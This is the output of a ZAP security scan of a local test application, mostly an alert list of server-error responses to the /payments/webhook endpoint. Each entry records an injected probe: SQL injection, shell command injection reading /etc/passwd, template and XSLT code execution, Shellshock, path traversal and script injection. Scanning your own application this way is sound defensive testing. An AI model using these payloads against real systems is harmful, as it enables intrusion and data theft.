# ZAP Scanning Report

ZAP by [Checkmarx](https://checkmarx.com/).


## Summary of Alerts

| Risk Level | Number of Alerts |
| --- | --- |
| High | 0 |
| Medium | 0 |
| Low | 2 |
| Informational | 4 |




## Insights

| Level | Reason | Site | Description | Statistic |
| --- | --- | --- | --- | --- |
| Medium | Exceeded High | http://host.docker.internal:3000 | Percentage of responses with status code 4xx | 92 % |
| Low | Warning |  | ZAP warnings logged - see the zap.log file for details | 18    |
| Info | Informational |  | Percentage of network failures | 1 % |
| Info | Exceeded Low | http://host.docker.internal:3000 | Percentage of responses with status code 5xx | 6 % |
| Info | Informational | http://host.docker.internal:3000 | Percentage of endpoints with content type application/json | 100 % |
| Info | Informational | http://host.docker.internal:3000 | Percentage of endpoints with method GET | 35 % |
| Info | Informational | http://host.docker.internal:3000 | Percentage of endpoints with method POST | 64 % |
| Info | Informational | http://host.docker.internal:3000 | Count of total endpoints | 412    |







## Alerts

| Name | Risk Level | Number of Instances |
| --- | --- | --- |
| A Server Error response code was returned by the server | Low | 199 |
| Application Error Disclosure | Low | 1 |
| A Client Error response code was returned by the server | Informational | 216 |
| Authentication Request Identified | Informational | 1 |
| Non-Storable Content | Informational | 1 |
| Storable and Cacheable Content | Informational | Systemic |




## Alert Detail



### [ A Server Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Low (High)

### Description

A response code of 500 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://host.docker.internal:3000/payments/webhook%3Fclass.module.classLoader.DefaultAssertionStatus=nonsense
  * Node Name: `http://host.docker.internal:3000/payments/webhook (class.module.classLoader.DefaultAssertio...)("John Doe")`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/auth/login
  * Node Name: `http://host.docker.internal:3000/auth/login ()(------61f2e1df-b1a4-4b8b-864a-9274193f82b4
Content-Disposition: form-data; name="1"

{}
------61f2e1df-b1a4-4b8b-864a-9274193f82b4
Content-Disposition: form-data; name="0"

["$1:a:a"]
------61f2e1df-b1a4-4b8b-864a-9274193f82b4--
)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("'; select \"java.lang.Thread.sleep\"(15000) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("'\"<img src=x onerror=prompt()>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("'\"<scrIpt>alert(1);</scRipt>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("'\"\u0000<scrIpt>alert(1);</scRipt>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("'case when cast(pg_sleep(15.0) as varchar) > '' then 0 else 1 end -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("() { :;}; /bin/sleep 15")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("() { :;}; echo 'x-powered-by: ShellShock-Vulnerable'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("(DBMS_SESSION.SLEEP(15))")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("); select \"java.lang.Thread.sleep\"(15000) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("../../../../../../../../../../../../../../../../")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("../../../../../../../../../../../../../../../../Windows/system.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("../../../../../../../../../../../../../../../../etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\Windows\\system.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("/WEB-INF/web.xml")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("/etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("/webhook")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("0W45pz4p")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("5;URL='https://7415815586491904647.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("5;URL='https://7415815586491904647.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("7415815586491904647.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("; select \"java.lang.Thread.sleep\"(15000) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe / (DBMS_SESSION.SLEEP(15)) ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe / \"java.lang.Thread.sleep\"(15000) ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe / case when cast(pg_sleep(15.0) as varchar) > '' then 0 else 1 end ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe / sleep(15) ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe and 0 in (select sleep(15) ) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe and exists ( select \"java.lang.Thread.sleep\"(15000) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME') -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe and exists (DBMS_SESSION.SLEEP(15)) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe or 0 in (select sleep(15) ) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe where 0 in (select sleep(15) ) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe&sleep 15.0&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe&timeout /T 15.0")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' / (DBMS_SESSION.SLEEP(15)) / '")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' / \"java.lang.Thread.sleep\"(15000) / '")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' / sleep(15) / '")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' and 0 in (select sleep(15) ) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' and exists ( select \"java.lang.Thread.sleep\"(15000) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME') -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe' where 0 in (select sleep(15) ) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'&sleep 15.0&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'&timeout /T 15.0&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe';sleep 15.0;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe';start-sleep -s 15.0")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'|timeout /T 15.0")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe) ' WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe) WAITFOR DELAY '0:0:15' (")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe) WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe) \" WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe)) ' WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe)) WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe)) \" WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe0W45pz4p")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe;sleep 15.0;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe;start-sleep -s 15.0 #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
